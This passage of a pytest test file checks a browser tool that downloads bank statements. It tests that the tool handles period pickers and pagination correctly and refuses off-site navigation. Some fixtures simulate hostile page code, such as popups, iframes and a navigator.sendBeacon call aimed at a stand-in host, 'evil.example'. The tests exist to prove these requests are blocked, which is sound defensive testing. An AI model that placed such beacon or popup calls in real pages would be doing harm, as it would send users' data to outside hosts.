STMT_FIX = "Statement 07/31/2030 (124K, PDF)"


@pytest.mark.parametrize("which", ["opener", "2029"])
def test_a_turned_off_picker_or_year_never_keeps_the_opening_view_from_downloading(
        open_site, tmp_path, monkeypatch, which):
    fake = Fake(disabled=which)
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    monkeypatch.setattr(app, "page", lambda: pg)
    from paperpull_core import listing
    with pytest.raises(listing.ListNotRead):
        app.cmd_run("get-new")
    assert "r1" in fake.downloads
    assert fake.posts == [] or which == "2029"


def test_a_yearly_second_row_never_changes_the_count_of_a_recent_record(open_site, tmp_path):
    rows = {RECENT: [("orig", STMT)], "2031": [], "2030": [("orig", STMT), ("fix", STMT_FIX)],
            "2029": []}
    fake = Fake(rows=rows)
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    docs = _discover(app, pg)
    first = next(d for d in docs if d.date_text == "2030-07-31")
    assert (first.period, first.rows) == (RECENT, 1)
    assert site.unproven_periods(docs)[2] >= 1            # the doubt is counted
    doc = _record(app, "2030-07-31")
    app.download_one(pg, doc, "orig.pdf")
    assert app.progress.get(doc.key)["state"] == "Completed" and fake.downloads == ["orig"]


def test_a_record_is_matched_only_in_its_own_view_after_the_tab_was_left_on_a_year(
        open_site, tmp_path):
    rows = {RECENT: [("orig", STMT)], "2031": [],
            "2030": [("fix", STMT_FIX), ("t30", "1099-INT 12/31/2030 (22K, PDF)")], "2029": []}
    fake = Fake(rows=rows)
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    _discover(app, pg)
    tax, statement = _record(app, "2030-12-31"), _record(app, "2030-07-31")
    assert (tax.listed_in, statement.listed_in) == ("2030", RECENT)
    app.download_one(pg, tax, "tax.pdf")                  # leaves the tab on 2030
    assert _shown(pg) == "For time period 2030"
    app.download_one(pg, statement, "orig.pdf")
    assert app.progress.get(statement.key)["state"] == "Completed"
    assert fake.downloads == ["t30", "orig"]              # not the correction of the year


def test_a_list_that_has_not_loaded_is_not_taken_for_the_period_even_if_its_dates_fit(open_site):
    fake = Fake("slowlist", order=[RECENT, "2031"])
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert [d.date_text for d in docs] == ["2031-09-30"]
    assert site.unproven_periods(docs)[2] >= 1


def test_a_view_that_loaded_through_the_period_list_answer_counts(open_site):
    docs = site.collect_download_docs(open_site(Fake()))
    assert site.unproven_periods(docs) == (0, 0, 0)


def test_two_addresses_that_differ_in_more_than_their_signature_are_two_documents(open_site):
    rows = {RECENT: [("s1", STMT, "/edocs/documents/view?statementId=1")], "2031": [],
            "2030": [("s2", STMT, "/edocs/documents/view?statementId=2")], "2029": []}
    docs = site.collect_download_docs(open_site(Fake(rows=rows)))
    assert [d.date_text for d in docs] == ["2030-07-31"] and docs[0].period == RECENT
    assert site.unproven_periods(docs)[2] >= 1


def test_the_same_address_with_another_signature_is_one_document(open_site):
    rows = {RECENT: [("s1", STMT, "/edocs/documents/view?statementId=1&X-Amz-Signature=aaa")],
            "2031": [], "2030": [("s1", STMT, "/edocs/documents/view?statementId=1&X-Amz-Signature=bbb")],
            "2029": []}
    docs = site.collect_download_docs(open_site(Fake(rows=rows)))
    assert [d.date_text for d in docs] == ["2030-07-31"]
    assert site.unproven_periods(docs) == (0, 0, 0)


def test_a_picker_found_by_its_name_is_used_when_its_id_changed(open_site):
    docs = site.collect_download_docs(open_site(Fake("noid")))
    assert sorted({d.period for d in docs}) == ["2029", "2030", RECENT]


def test_an_error_beside_a_tax_link_is_a_failed_load(open_site):
    fake = Fake(messages={"2029": "We could not load your statements. Please try again."})
    docs = site.collect_download_docs(open_site(fake))
    assert site.unproven_periods(docs) == (0, 1, 0)
    assert "2029-12-31" not in {d.date_text for d in docs}


def test_a_year_that_answers_503_is_not_read_and_the_rest_is(open_site):
    fake = Fake("http503")
    docs = site.collect_download_docs(open_site(fake))
    assert any(p.endswith("/period/2030") for p in fake.posts)
    assert "2030-07-31" not in {d.date_text for d in docs}
    assert {"2031-09-30", "2029-06-30"} <= {d.date_text for d in docs}
    assert site.unproven_periods(docs)[2] == 1


def test_a_control_inside_the_picker_is_not_pressed(open_site):
    pg = open_site(Fake("pickerchild"))
    docs = site.collect_download_docs(pg)
    assert pg.evaluate("window.childPresses") == 0
    assert [d.date_text for d in docs] == ["2031-09-30"] and site.unproven_periods(docs)[2] >= 1


EXTRA = ("y30b", "Statement 03/31/2030 (120K, PDF)")
EXTRA_R = ("r0", "Statement 08/31/2031 (120K, PDF)")


def test_paginated_views_are_read_through_the_real_show_more(open_site):
    fake = Fake(more={"2030": {"kind": "button", "rows": [EXTRA]},
                      RECENT: {"kind": "button", "rows": [EXTRA_R]}})
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert {"2030-03-31", "2031-08-31"} <= {d.date_text for d in docs}
    assert site.unproven_periods(docs) == (0, 0, 0)


def test_paginated_submit_button_in_a_year_is_not_pressed_and_the_year_is_not_read(open_site):
    fake = Fake(more={"2030": {"kind": "submit", "rows": [EXTRA]}})
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert fake.submitted == []
    assert "2030-07-31" not in {d.date_text for d in docs}
    assert site.unproven_periods(docs)[2] >= 1


def test_paginated_submit_button_in_the_opening_view_is_not_pressed(open_site):
    fake = Fake(more={RECENT: {"kind": "submit", "rows": [EXTRA_R]}})
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert fake.submitted == [] and "2031-09-30" in {d.date_text for d in docs}


def test_paginated_link_that_leaves_the_page_stops_the_run(open_site):
    fake = Fake(more={"2030": {"kind": "link", "rows": [EXTRA]}})
    pg = open_site(fake)
    with pytest.raises(pressing.Stop) as stopped:
        site.collect_download_docs(pg)
    assert fake.offhost == [] and fake.submitted == []
    assert "2031-09-30" in {d.date_text for d in stopped.value.partial}


def test_paginated_link_off_wells_fargo_is_not_pressed_and_the_year_is_not_read(open_site):
    fake = Fake(more={"2030": {"kind": "link", "href": "https://evil.example/x", "rows": [EXTRA]}})
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert fake.offhost == [] and "2030-07-31" not in {d.date_text for d in docs}
    assert site.unproven_periods(docs)[2] >= 1 and urlsplit(pg.url).path == "/edocs/documents"


# -- the review of f1a19c57 -----------------------------------------------------------

def test_paginated_refused_show_more_in_the_opening_view_leaves_the_list_not_whole(open_site):
    fake = Fake(more={RECENT: {"kind": "submit", "rows": [EXTRA_R]}})
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert fake.submitted == [] and "2031-09-30" in {d.date_text for d in docs}
    assert site.unproven_periods(docs)[2] >= 1


def test_a_covered_picker_is_not_read_and_never_stops_the_run(open_site):
    pg = open_site(Fake("covered"))
    docs = site.collect_download_docs(pg)
    assert [d.date_text for d in docs] == ["2031-09-30"] and site.unproven_periods(docs)[2] >= 1


def test_a_failed_return_to_the_opening_view_reloads_the_page_once(open_site, tmp_path, monkeypatch):
    fake = Fake()
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    _discover(app, pg)
    doc = _record(app, "2031-09-30")
    site._choose_period(pg, "2030")                      # the tab is left on a year
    real, calls = site._show_view, []

    def fails_once(*args, **kwargs):
        calls.append(1)
        if len(calls) == 1:
            raise site.PeriodNotRead("the picker did not answer")
        return real(*args, **kwargs)

    monkeypatch.setattr(site, "_show_view", fails_once)
    app.download_one(pg, doc, "r1.pdf")
    assert app.progress.get(doc.key)["state"] == "Completed" and fake.downloads == ["r1"]


def test_a_caption_that_changes_beside_old_rows_does_not_prove_the_view_loaded(open_site):
    fake = Fake("caption", order=[RECENT, "2031"])
    docs = site.collect_download_docs(open_site(fake))
    assert site.unproven_periods(docs)[2] >= 1


def test_another_years_answer_never_proves_recent_loaded(open_site):
    fake = Fake("wrongyear", start="2030")
    docs = site.collect_download_docs(open_site(fake))
    assert ("2030-07-31", RECENT) not in {(d.date_text, d.period) for d in docs}
    assert site.unproven_periods(docs)[2] >= 1


def test_a_year_that_shows_up_when_the_menu_is_opened_again_is_surveyed(open_site):
    docs = site.collect_download_docs(open_site(Fake("grows")))
    assert "2029" in {d.period for d in docs}


def test_a_picker_named_by_aria_labelledby_is_found(open_site):
    docs = site.collect_download_docs(open_site(Fake("extlabel")))
    assert sorted({d.period for d in docs}) == ["2029", "2030", RECENT]


def test_a_list_of_years_with_another_name_is_not_read_and_not_taken_for_no_picker(open_site):
    docs = site.collect_download_docs(open_site(Fake("othername")))
    assert [d.date_text for d in docs] == ["2031-09-30"] and site.unproven_periods(docs)[2] >= 1


def test_a_tax_link_does_not_prove_the_statements_of_a_year_loaded(open_site):
    rows = {**ROWS, "2031": [("t31", "1099-INT 12/31/2031 (22K, PDF)")]}
    docs = site.collect_download_docs(open_site(Fake(rows=rows, messages={"2031": "No results"})))
    assert site.unproven_periods(docs)[0] == 1


def test_a_blank_document_id_is_no_id(open_site):
    rows = {RECENT: [("a", STMT, "/edocs/documents/view/a.pdf?docId=")], "2031": [],
            "2030": [("b", STMT, "/edocs/documents/view/b.pdf?docId=")], "2029": []}
    docs = site.collect_download_docs(open_site(Fake(rows=rows)))
    assert site.unproven_periods(docs)[2] >= 1


def test_an_unnamed_control_inside_the_picker_is_not_pressed(open_site):
    pg = open_site(Fake("unnamedkid"))
    docs = site.collect_download_docs(pg)
    assert pg.evaluate("window.childPresses") == 0 and site.unproven_periods(docs)[2] >= 1


def test_a_plain_arrow_icon_in_the_picker_is_fine(open_site):
    docs = site.collect_download_docs(open_site(Fake("arrow")))
    assert sorted({d.period for d in docs}) == ["2029", "2030", RECENT]


def test_paginated_year_whose_request_redirects_late_never_leaves_wells_fargo(open_site):
    fake = Fake(more={"2030": {"kind": "button", "delayed": True, "rows": [EXTRA]}})
    pg = open_site(fake)
    docs = site.collect_download_docs(pg)
    assert fake.offhost == [] and "2030-03-31" in {d.date_text for d in docs}




# -- the review of 5233ba6f ---------------------------------------------------------

def test_a_hidden_option_is_not_pressed_and_never_stops_the_run(open_site):
    docs = site.collect_download_docs(open_site(Fake("hiddenopt")))
    assert sorted({d.period for d in docs}) == ["2029", RECENT]
    assert site.unproven_periods(docs)[2] == 1


@pytest.mark.parametrize("slow", [False, True])
def test_a_page_opened_again_on_a_sign_in_page_ends_the_run_and_records_nothing(
        open_site, tmp_path, monkeypatch, capsys, slow):
    fake = Fake()
    pg = open_site(fake)
    app = _app(tmp_path, pg)
    _discover(app, pg)
    doc = _record(app, "2031-09-30")
    site._choose_period(pg, "2030")
    real, calls = site._show_view, []

    def fails_once(*args, **kwargs):
        calls.append(1)
        if len(calls) == 1:
            fake.signin = True
            raise site.PeriodNotRead("the picker did not answer")
        return real(*args, **kwargs)

    monkeypatch.setattr(site, "_show_view", fails_once)
    reload = pg.reload

    def slowly(**kw):
        reload(**kw)
        raise TimeoutError("the page did not finish")
    if slow:
        monkeypatch.setattr(pg, "reload", slowly)
    recorded = []
    keep = app._record
    monkeypatch.setattr(app, "_record", lambda d, state, **kw: (recorded.append(state.value),
                                                               keep(d, state, **kw)))

    monkeypatch.setattr(app, "check_session", lambda page: None)
    monkeypatch.setattr(app_mod.browser_launcher, "ask_or_none",
                        lambda prompt: pytest.fail("it waited for a sign-in and went on"))
    from paperpull_core import listing
    with pytest.raises(listing.ListNotRead):    # so a new list is offered, and never Resume
        app.download_one(pg, doc, "r1.pdf")
    assert "sign in again" in capsys.readouterr().out
    assert recorded == [] and fake.downloads == [] and app.progress.get(doc.key) is None


def test_a_hidden_year_that_shows_up_on_a_later_opening_is_counted(open_site):
    docs = site.collect_download_docs(open_site(Fake("hiddenlate")))
    assert site.unproven_periods(docs)[2] == 1


def test_rows_prove_nothing_unless_the_section_is_told_both_times(open_site):
    pg = open_site(Fake("outside"))
    pg.evaluate("document.getElementById('sec').removeAttribute('aria-labelledby')")
    late = site._rows_text(pg)
    assert late is None
    pg.evaluate("document.getElementById('sec').setAttribute('aria-labelledby', 'head')")
    pg.evaluate("document.getElementById('outside').remove()")
    before = site._rows_text(pg)
    assert before and not site._rows_changed(pg, late) and not site._rows_changed(pg, before)
    pg.evaluate("document.querySelector('#rows a').textContent = 'Statement 07/31/2030 (1K, PDF)'")
    assert site._rows_changed(pg, before) and not site._rows_changed(pg, late)


def _paged(link_href="", replaced=False):
    from unittest.mock import MagicMock

    def control(text, fails, href=""):
        got = MagicMock()
        got.count.return_value = 1
        got.first.is_visible.return_value = True
        got.first.inner_text.return_value = text
        got.first.evaluate.return_value = {"submits": False, "links": [href] if href else []}
        if fails:
            got.first.click.side_effect = TimeoutError("did not go through")
        else:
            got.first.click.side_effect = lambda: setattr(got.count, "return_value", 0)
        return got
    button = control("Show more statements", True)
    fresh = control("Show more statements", False)
    link = control("View older statements", False, link_href)
    page = MagicMock()
    page.url = EDOCS

    def by_role(role, name):
        if role == "link":
            return link
        return fresh if replaced and link.first.click.call_count else button
    page.get_by_role.side_effect = by_role
    return site.expand_all(page), button.first.click, link.first.click, fresh.first.click


def test_paginated_link_is_still_pressed_after_the_button_did_not_go_through():
    whole, button, link, _fresh = _paged()
    assert whole is False and link.call_count == 1 and button.call_count <= 3


def test_paginated_new_button_the_link_brought_is_pressed_too():
    whole, button, link, fresh = _paged(replaced=True)
    assert whole is False and (button.call_count, link.call_count, fresh.call_count) == (1, 1, 1)


def test_paginated_link_to_another_site_is_never_pressed_in_the_opening_view():
    whole, _button, link, _fresh = _paged("https://evil.example/archive")
    assert whole is False and link.call_count == 0


@pytest.mark.parametrize("problem, presses", [("lookup", 0), ("guard", 0), ("limit", 30)])
def test_pagination_without_a_proven_end_is_partial(problem, presses):
    from unittest.mock import MagicMock, Mock

    page = MagicMock()
    button, link = Mock(), Mock()
    page.get_by_role.side_effect = lambda role, **kwargs: button if role == "button" else link
    link.count.return_value = 0
    button.count.return_value = 1
    button.first.is_visible.return_value = True
    button.first.inner_text.return_value = "Show more statements"
    button.first.evaluate.return_value = {"submits": False, "links": []}
    if problem == "lookup":
        button.count.side_effect = TimeoutError
    if problem == "guard":
        button.first.inner_text.return_value = "Make a payment"

    assert site.expand_all(page) is False
    assert button.first.click.call_count == presses
    link.first.click.assert_not_called()


def test_an_address_signed_anew_is_no_change_of_rows(open_site):
    pg = open_site(Fake())
    before = site._rows_text(pg)
    pg.evaluate("const a = document.querySelector('#rows a');"
                "a.setAttribute('href', a.getAttribute('href') + '?sig=new')")
    assert not site._rows_changed(pg, before)
    pg.evaluate("document.querySelector('#rows a').href = '/edocs/documents/download/other.pdf'")
    assert site._rows_changed(pg, before)


def test_paginated_opening_link_cannot_start_a_navigation(open_site):
    fake = Fake(more={RECENT: {"kind": "link", "href": "/edocs/archive-opening"}})
    pg = open_site(fake)
    with pytest.raises(site.PeriodUnsafe) as stopped:
        site.collect_download_docs(pg)
    assert [doc.period for doc in stopped.value.partial] == [RECENT]
    assert pg.url == EDOCS and fake.offhost == []


def test_paginated_link_cannot_redirect_an_existing_preview_off_wells_fargo(open_site):
    fake = Fake(more={RECENT: {"kind": "link"}})
    pg = open_site(fake)
    with pg.expect_popup() as opened:
        pg.evaluate("() => { window.open('/preview', 'statementPreview'); }")
    preview = opened.value
    pg.locator(".morebtn").evaluate("""(el) => {
        el.target = 'statementPreview';
        el.addEventListener('click', e => e.stopImmediatePropagation(), true);
    }""")
    with pytest.raises(site.PeriodUnsafe):
        site.collect_download_docs(pg)
    assert fake.offhost == [] and not preview.is_closed()


def test_a_period_press_cannot_navigate_while_the_new_rows_are_pending(open_site):
    fake = Fake("late_navigation")
    pg = open_site(fake)
    with pytest.raises(site.PeriodUnsafe) as stopped:
        site.collect_download_docs(pg)
    assert "2031-09-30" in {doc.date_text for doc in stopped.value.partial}
    assert pg.url == EDOCS and fake.offhost == []


def test_a_period_popup_cannot_send_its_first_request(open_site):
    fake = Fake("external_popup")
    pg = open_site(fake)
    with pytest.raises(site.PeriodUnsafe):
        site.collect_download_docs(pg)
    assert fake.offhost == [] and pg.context.pages == [pg]


def test_the_browser_holds_the_first_request_of_a_document_popup(browser):
    # A context route can answer before the browser watch sees the request.
    # A document press may open a window, so the browser must stop it here.
    with browser.new_context(offline=True) as ctx:
        pg = ctx.new_page()
        with pytest.raises(site.PeriodUnsafe), site._StaysOnHost(pg, document=True) as watch:
            pg.evaluate("() => { window.open('https://evil.example/archive'); }")
            for _ in range(20):
                if watch.refused:
                    break
                pg.wait_for_timeout(100)
        assert "Document" in watch.refused


@pytest.mark.parametrize("inside", ["grandchild", "subframe", "subframe_with_busy_tab"])
def test_a_preview_cannot_open_another_site_in_a_tab_or_frame(browser, inside):
    with browser.new_context(offline=True) as ctx:
        pg = ctx.new_page()
        if inside == "subframe_with_busy_tab":
            other = ctx.new_page()
        with pg.expect_popup() as opened:
            pg.evaluate("() => { window.open('about:blank'); }")
        preview = opened.value
        with pytest.raises(site.PeriodUnsafe) as stopped, site._StaysOnHost(pg) as watch:
            if inside == "subframe_with_busy_tab":
                other.evaluate("""() => setTimeout(() => {
                    const end = Date.now() + 6000;
                    while (Date.now() < end) {}
                }, 0)""")
                pg.wait_for_timeout(300)
            if inside == "grandchild":
                preview.evaluate("() => { window.open('https://evil.example/archive'); }")
            else:
                preview.evaluate("""() => {
                    const frame = document.createElement('iframe');
                    frame.src = 'https://evil.example/archive';
                    document.body.appendChild(frame);
                }""")
            for _ in range(20):
                if watch.refused:
                    break
                pg.wait_for_timeout(100)
        assert "Document" in watch.refused and stopped.value.list_unread
        assert not preview.is_closed()


def test_a_new_preview_cannot_send_a_beacon_off_site(browser):
    with browser.new_context(offline=True) as ctx:
        pg = ctx.new_page()
        url = SIGNED_IN + "/preview"
        ctx.route(url, lambda route: route.fulfill(content_type="text/html", body="<p>Preview</p>"))
        with pytest.raises(site.PeriodUnsafe) as stopped, site._StaysOnHost(pg, document=True) as watch:
            with pg.expect_popup() as opened:
                pg.evaluate("url => { window.open(url); }", url)
            preview = opened.value
            preview.wait_for_load_state()
            ctx.unroute(url)
            assert preview.evaluate("navigator.sendBeacon('https://evil.example/beacon', 'x')")
            for _ in range(20):
                if watch.refused:
                    break
                pg.wait_for_timeout(100)
        assert watch.refused == ["Ping"] and stopped.value.list_unread


def test_a_statement_button_in_a_historical_form_is_not_pressed(open_site, tmp_path, monkeypatch):
    pg = open_site(Fake(rows={**ROWS, "2030": [("submit", STMT, "")]}))
    wait = pg.wait_for_timeout
    monkeypatch.setattr(pg, "wait_for_timeout", lambda ms: wait(min(ms, 150)))
    pg.evaluate("""document.addEventListener('submit', e => {
        e.preventDefault(); window.submissions = (window.submissions || 0) + 1;
    });""")
    assert not site.download_bill(pg, tmp_path, "2030-07-31", tmp_path / "out.pdf",
                                  "Account Statement - July 31, 2030", period="2030")
    assert _shown(pg) == "For time period 2030"
    assert pg.evaluate("window.submissions || 0") == 0


@pytest.mark.parametrize("variant", ["caption", "application_error"])
def test_two_failed_switches_cannot_lend_stale_rows_to_the_next_download(
        open_site, tmp_path, monkeypatch, variant):
    fake = Fake(variant, rows={**ROWS, RECENT: [("orig", STMT)]})
    pg = open_site(fake)
    monkeypatch.setattr(site, "_SHOW_MS", 2000)
    for _ in range(2):
        assert not site.download_bill(pg, tmp_path, "2030-07-31", tmp_path / "out.pdf",
                                      "Account Statement - July 31, 2030", period="2030")
    assert fake.downloads == []


@pytest.mark.parametrize("opening_problem", ["error", "unread"])
def test_discover_keeps_the_other_periods_but_marks_a_bad_opening_view_partial(
        open_site, tmp_path, monkeypatch, opening_problem):
    messages = {RECENT: "We could not load your statements."} if opening_problem == "error" else {}
    pg = open_site(Fake(messages=messages))
    app = _app(tmp_path, pg)
    monkeypatch.setattr(app, "page", lambda: pg)
    read_control = site._read_control

    def read(el, *args, **kwargs):
        if opening_problem == "unread" and _shown(pg) == "For time period " + RECENT:
            raise TimeoutError
        return read_control(el, *args, **kwargs)

    monkeypatch.setattr(site, "_read_control", read)
    app.cmd_discover(quiet=True, finish=False)
    from paperpull_core import listing
    assert listing.last(app) == listing.STOPPED
    assert _record(app, "2029-06-30").listed_in == "2029"


# These checks also run without a browser.

def test_picker_labels_do_not_read_input_values():
    assert "e.value" not in site._LABELS_JS


def _paused(cdp, url, method="POST", kind="Fetch", frame=None):
    handle = dict(call.args for call in cdp.on.call_args_list)["Fetch.requestPaused"]
    handle({"requestId": "request", "frameId": frame, "resourceType": kind,
            "request": {"url": url, "method": method}})
    return cdp.send.call_args.args[0]


@pytest.mark.parametrize("document", [True, False], ids=["download", "pagination"])
def test_statement_presses_block_non_get_requests_even_to_the_list(document):
    from unittest.mock import MagicMock

    page = MagicMock(url=EDOCS)
    with pytest.raises(site.PeriodUnsafe) as stopped, site._StaysOnHost(page, document=document) as watch:
        for kind, method, allowed in (("Fetch", "POST", False), ("XHR", "PUT", False),
                                      ("XHR", "GET", True)):
            watch._paused({"requestId": method, "resourceType": kind, "request": {
                "url": SIGNED_IN + "/edocs/documents/statement/list", "method": method}})
            args = {"requestId": method}
            if allowed:
                watch._cdp.send.assert_any_call("Fetch.continueRequest", args)
            else:
                watch._cdp.send.assert_any_call("Fetch.failRequest", dict(args, errorReason="Aborted"))
    assert stopped.value.list_unread


def test_a_paginated_submit_with_an_unreadable_dom_is_never_pressed():
    from unittest.mock import MagicMock

    page = MagicMock()
    button = page.get_by_role.return_value
    page.get_by_role.side_effect = lambda role, **kw: button if role == "button" else MagicMock(
        **{"count.return_value": 0})
    button.count.return_value = 1
    button.first.inner_text.return_value = "Show more statements"
    button.first.evaluate.side_effect = TimeoutError
    button.first.click.side_effect = lambda: setattr(button.count, "return_value", 0)
    assert site.expand_all(page) is False
    button.first.click.assert_not_called()


def test_paginated_opening_navigation_stops_instead_of_trying_the_next_control(monkeypatch):
    from contextlib import contextmanager
    from unittest.mock import MagicMock

    page = MagicMock(url=EDOCS)
    link = page.get_by_role.return_value
    page.get_by_role.side_effect = lambda role, **kw: link if role == "link" else MagicMock(
        **{"count.return_value": 0})
    link.count.return_value = 1
    link.first.inner_text.return_value = "Show more statements"
    link.first.evaluate.return_value = {"submits": False, "links": ["/edocs/archive"]}
    link.first.click.side_effect = lambda: setattr(link.count, "return_value", 0)

    @contextmanager
    def watch(page):
        yield
        raise site._unsafe("a statement time period press tried to leave the page")

    monkeypatch.setattr(site, "_StaysOnHost", watch)
    with pytest.raises(site.PeriodUnsafe):
        site.expand_all(page)


def test_paginated_opening_link_keeps_the_rows_surveyed_before_the_press(monkeypatch):
    from unittest.mock import MagicMock

    page = MagicMock(url=EDOCS)
    link = page.get_by_role.return_value
    link.count.return_value = 1
    look = site._Survey([site._Seen(0, STMT, "", "2030-07-31", "statement", 1, ())])
    look.held = []
    survey = MagicMock(return_value=look)
    monkeypatch.setattr(site, "_survey", survey)
    monkeypatch.setattr(site, "_opening_period", lambda *args: RECENT)
    monkeypatch.setattr(site, "account_picker", lambda pg: (None, []))
    monkeypatch.setattr(site, "_section", lambda pg: None)
    looked = []

    def expand(pg, before):
        before()
        looked.append(survey.call_count)
        raise site._unsafe("a statement control tried to leave the page")

    monkeypatch.setattr(site, "expand_all", expand)
    with pytest.raises(site.PeriodUnsafe) as stopped:
        site.collect_download_docs(page)
    assert looked == [1]
    assert [(doc.date_text, doc.period) for doc in stopped.value.partial] == [("2030-07-31", RECENT)]


@pytest.fixture
def period_switch(monkeypatch):
    from unittest.mock import MagicMock

    page, box = MagicMock(url=EDOCS), MagicMock()
    caption = [RECENT]
    monkeypatch.setattr(site, "_find_picker", lambda pg: box)
    monkeypatch.setattr(site, "_period_shown", lambda box: caption[0])
    monkeypatch.setattr(site, "_period_options", lambda *a: (MagicMock(), [RECENT, "2030"]))
    monkeypatch.setattr(site, "_period_option", lambda el: "2030")
    monkeypatch.setattr(site, "_press_is_safe", lambda *a, **kw: None)
    monkeypatch.setattr(site, "_picker_showing", lambda pg, wanted: box)
    monkeypatch.setattr(site, "_rows_text", lambda pg: ("old rows",))
    monkeypatch.setattr(site, "_SHOW_MS", 500)
    monkeypatch.setattr(pressing, "click", lambda *a, **kw: caption.__setitem__(0, "2030"))
    return page


def test_the_request_watch_is_still_on_during_the_list_wait(period_switch, monkeypatch):
    from contextlib import contextmanager

    watched = False
    waits = []

    @contextmanager
    def watch(page, **kwargs):
        nonlocal watched
        watched = True
        try:
            yield
        finally:
            watched = False

    def wait(ms):
        waits.append(ms)
        if len(waits) == 2:
            assert watched, "the tab could leave while the new list is pending"

    monkeypatch.setattr(site, "_StaysOnHost", watch)
    period_switch.wait_for_timeout.side_effect = wait
    with pytest.raises(site.PeriodNotRead):
        site._choose_period(period_switch, "2030")


def test_a_failed_switch_does_not_make_its_caption_proof_of_the_view(period_switch):
    for _ in range(2):
        with pytest.raises(site.PeriodNotRead):
            site._choose_period(period_switch, "2030")


def test_another_list_answer_ending_in_the_year_cannot_prove_the_period(period_switch, monkeypatch):
    from unittest.mock import Mock

    request = Mock(url=SIGNED_IN + "/edocs/documents/statement/list/other/period/2030")
    request.response.return_value.status = 200
    request.response.return_value.body.return_value = b'"ok"'

    def switch(*args, **kwargs):
        listeners = dict(call.args for call in period_switch.on.call_args_list)
        listeners["request"](request)
        listeners["requestfinished"](request)

    monkeypatch.setattr(pressing, "click", switch)
    with pytest.raises(site.PeriodNotRead):
        site._choose_period(period_switch, "2030")
    request.response.assert_not_called()


@pytest.mark.parametrize("message, body", [
    ("We could not load your statements.", b'"ok"'),
    ("Failed to load statements.", b'"ok"'),
    ("", b'{"error":"Failed to load statements."}'),
    ("", b'{"errors":["Private 9876"]}'),
    ("", b'{"success":false}'),
    ("", b'<html>Not a list</html>'),
])
def test_a_success_status_with_a_section_error_leaves_the_period_unread(
        period_switch, monkeypatch, message, body):
    from types import SimpleNamespace
    from unittest.mock import Mock

    click = pressing.click

    def switch(*args, **kwargs):
        click(*args, **kwargs)
        request = SimpleNamespace(url=SIGNED_IN + "/edocs/documents/statement/list/account/a1/period/2030",
                                  response=lambda: SimpleNamespace(status=200, body=lambda: body))
        listeners = dict(call.args for call in period_switch.on.call_args_list)
        listeners["request"](request)
        listeners["requestfinished"](request)

    monkeypatch.setattr(pressing, "click", switch)
    section, controls = Mock(), Mock()
    section.inner_text.return_value = f"For time period 2030\n{STMT}\n{message}"
    section.locator.return_value.count.return_value = 0
    controls.count.return_value = 1
    controls.nth.return_value.inner_text.return_value = STMT
    monkeypatch.setattr(site, "_section", lambda pg: section)
    monkeypatch.setattr(site, "_bill_controls", lambda pg: controls)
    read = Mock()
    with pytest.raises(site.PeriodLoadFailed) as stopped:
        site._choose_period(period_switch, "2030", then=read)
    assert site._period_unread(period_switch)
    read.assert_not_called()
    docs = site._Found()
    site._soft(docs, stopped.value)
    assert site.unproven_periods(docs) == (0, 1, 0)
    if message:
        assert docs.evidence[0]["kept"][-2:] == ["load", "statements"]
    assert "9876" not in str(stopped.value) + str(stopped.value.facts) + str(vars(docs))


def _tabs(page):
    page.context.new_cdp_session.return_value.send.return_value = {"targetInfo": {"targetId": "work"}}
    browser = page.context.browser.new_browser_cdp_session.return_value
    tabs = [{"targetId": "work", "type": "page"}, {"targetId": "other", "type": "page"},
            {"targetId": "preview", "type": "page", "openerId": "work"}]
    browser.send.side_effect = lambda method, *args: {"targetInfos": tabs} if method == "Target.getTargets" else {}
    return browser, tabs


def test_other_tabs_requests_do_not_interrupt_a_listing_or_download(opening):
    browser, tabs = _tabs(opening)
    docs = site._Found()
    with site._keeping(opening, docs), site._StaysOnHost(opening):
        tabs.append({"targetId": "new", "type": "page", "openerId": "other"})
        for frame in ("other", "new"):
            for method, kind in (("GET", "XHR"), ("POST", "Fetch"), ("GET", "Document")):
                assert _paused(browser, "https://other.example/", method, kind, frame) == "Fetch.continueRequest"
    assert not any(site.unproven_periods(docs))
    with site._StaysOnHost(opening, document=True):
        assert _paused(browser, "https://other.example/", frame="other") == "Fetch.continueRequest"


def test_a_preview_cannot_borrow_a_list_post_and_its_refusal_counts(opening):
    browser, _ = _tabs(opening)
    docs = site._Found()
    with site._keeping(opening, docs), site._StaysOnHost(opening, list_post=True):
        url = SIGNED_IN + "/edocs/documents/statement/list"
        assert _paused(browser, url, frame="preview") == "Fetch.failRequest"
    assert site.unproven_periods(docs) == (0, 0, 1)


def test_a_beacon_is_paused_and_counted_only_in_the_statements_tabs(opening):
    browser, _ = _tabs(opening)
    docs = site._Found()
    with site._keeping(opening, docs), site._StaysOnHost(opening) as watch:
        patterns = next(call.args[1]["patterns"] for call in browser.send.call_args_list
                        if call.args[0] == "Fetch.enable")
        assert "Ping" in {pattern["resourceType"] for pattern in patterns}
        url = "https://other.example/beacon"
        assert _paused(browser, url, kind="Ping", frame="other") == "Fetch.continueRequest"
        assert _paused(browser, url, kind="Ping", frame="preview") == "Fetch.failRequest"
    assert watch.refused == ["Ping"] and site.unproven_periods(docs) == (0, 0, 1)


def test_an_unanswered_pause_stops_the_watch_and_keeps_the_partial_list(opening, monkeypatch):
    browser, _ = _tabs(opening)
    docs = site._Found()
    with pytest.raises(site.PeriodUnsafe) as stopped, site._keeping(opening, docs):
        with site._StaysOnHost(opening) as watch:
            monkeypatch.setattr(watch, "_answer", lambda *args: None)
            _paused(browser, SIGNED_IN + "/preview", method="GET", frame="preview")
    assert stopped.value.list_unread and stopped.value.partial is docs


CANCELLED = "Protocol error (Fetch.continueRequest): Invalid InterceptionId."


def _answers_raise(session, message):
    send = session.send.side_effect

    def answer(method, *args):
        if method in ("Fetch.continueRequest", "Fetch.failRequest"):
            raise RuntimeError(message)
        return send(method, *args) if send else session.send.return_value

    session.send.side_effect = answer


@pytest.mark.parametrize("frame, message", [
    (None, CANCELLED), ("preview", CANCELLED), ("other", CANCELLED), ("other", "Timeout")],
    ids=["statements_tab", "preview", "unrelated_tab", "unrelated_tab_other_error"])
def test_a_cancelled_or_unrelated_request_does_not_stop_the_watch(opening, frame, message):
